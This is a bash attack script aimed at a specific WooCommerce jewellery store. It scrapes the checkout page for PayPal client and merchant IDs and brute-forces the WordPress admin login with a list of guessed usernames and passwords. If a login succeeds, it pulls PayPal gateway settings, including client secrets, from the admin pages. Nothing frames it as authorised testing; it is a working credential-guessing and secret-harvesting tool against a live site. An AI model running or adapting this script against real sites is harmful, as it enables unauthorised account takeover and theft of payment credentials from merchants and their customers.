#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
echo "=========== STORE API PRODUCTS ==========="
curl -sS -k -m 25 -A "$UA" -c cj.txt -D h1.txt "$B/wp-json/wc/store/v1/cart" -o cart.json 2>/dev/null
NONCE=$(grep -i '^x-wc-store-api-nonce:' h1.txt | tr -d '\r' | awk '{print $2}')
CARTTOK=$(grep -i '^cart-token:' h1.txt | tr -d '\r' | awk '{print $2}')
echo "nonce=$NONCE carttok=${CARTTOK:0:16}"
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt "$B/wp-json/wc/store/v1/products?per_page=3" -o prods.json 2>/dev/null
python3 -c 'import json;d=json.load(open("prods.json"));[print(p["id"],p["name"][:40],p["permalink"]) for p in d]' 2>/dev/null
PID=$(python3 -c 'import json;d=json.load(open("prods.json"));print(d[0]["id"])' 2>/dev/null)
echo "PID=$PID"
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt -H "Nonce: $NONCE" -H 'Cart-Token: '"$CARTTOK" -H 'Content-Type: application/json' -X POST --data "{\"id\":$PID,\"quantity\":1}" "$B/wp-json/wc/store/v1/cart/add-item" -o add.json 2>/dev/null
echo "add=$(head -c 200 add.json)"
echo "=========== CHECKOUT PPCP CONFIG ==========="
curl -sS -k -m 30 -A "$UA" -c cj.txt -b cj.txt "$B/checkout/" -o co.html 2>/dev/null
echo "cosz=$(wc -c<co.html)"
grep -oaE 'client-id=[A-Za-z0-9_-]+|"clientId":"[^"]+"|"client_id":"[^"]+"|"merchant_id":"[^"]+"|"merchantId":"[^"]+"|data-client-token="[^"]{0,60}' co.html | sort -u | head -30
grep -oaE 'ppcp[A-Za-z_]*[Cc]onfig *[:=] *\{.{0,1200}' co.html | head -c 4000
echo
echo "=========== ROBUST WP LOGIN ==========="
login(){ rm -f ck.txt; curl -sS -k -m 18 -A "$UA" -c ck.txt "$B/wp-login.php" -o lp.html 2>/dev/null; curl -sS -k -m 18 -A "$UA" -b ck.txt -c ck.txt -o lo.html -w '%{http_code} %{redirect_url}' --data-urlencode "log=$1" --data-urlencode "pwd=$2" --data-urlencode "wp-submit=Log In" --data-urlencode "testcookie=1" "$B/wp-login.php" 2>&1 >/dev/null; echo "$?"; grep -qa 'wordpress_logged_in' ck.txt && echo "COOKIE_YES" || echo "COOKIE_NO"; }
for u in admin jeweladmin JewelEnvyAdmin436634 jeadmin; do
 for pw in jeweladmin jeweladmin123 Jewelenvy123 Jewelenvy2024 gillian123 jeweladmin1 admin123 Spring2024; do
  r=$(login "$u" "$pw"); ck=$(echo "$r"|grep -c COOKIE_YES)
  if [ "$ck" = "1" ]; then
    echo "LOGIN_OK user=$u pw=$pw"
    cp ck.txt ck_admin.txt
  fi
 done
 echo "done $u"
done
echo "=========== IF LOGGED IN: READ PPCP SETTINGS ==========="
if [ -f ck_admin.txt ]; then
  for pg in "wp-admin/admin.php?page=wc-settings&tab=checkout&section=ppcp-gateway" "wp-admin/admin.php?page=wc-settings&tab=checkout"; do
    curl -sS -k -m 30 -A "$UA" -b ck_admin.txt "$B/$pg" -o set.html 2>/dev/null
    echo "== $pg size=$(wc -c<set.html)"
    grep -oaE 'client_id|client_secret|client-id|APP-[A-Z0-9]{10,}|A22THS64KHCU4VQF|name="[a-z_]*(client_id|client_secret|merchant_id)[^"]*" value="[^"]*"' set.html | sort -u | head -40
    grep -oaE 'name="woocommerce-ppcp[^"]*"[^>]{0,120}' set.html | grep -iE 'client|secret|merchant' | head -20
  done
  echo "--- dashboard check"
  curl -sS -k -m 20 -A "$UA" -b ck_admin.txt -o dash.html -w '%{http_code}\n' "$B/wp-admin/" 2>/dev/null
  grep -oaE 'wp-admin-bar-my-account|Dashboard|wp-admin/profile.php' dash.html | head -3
fi
echo "end $(date -u)"
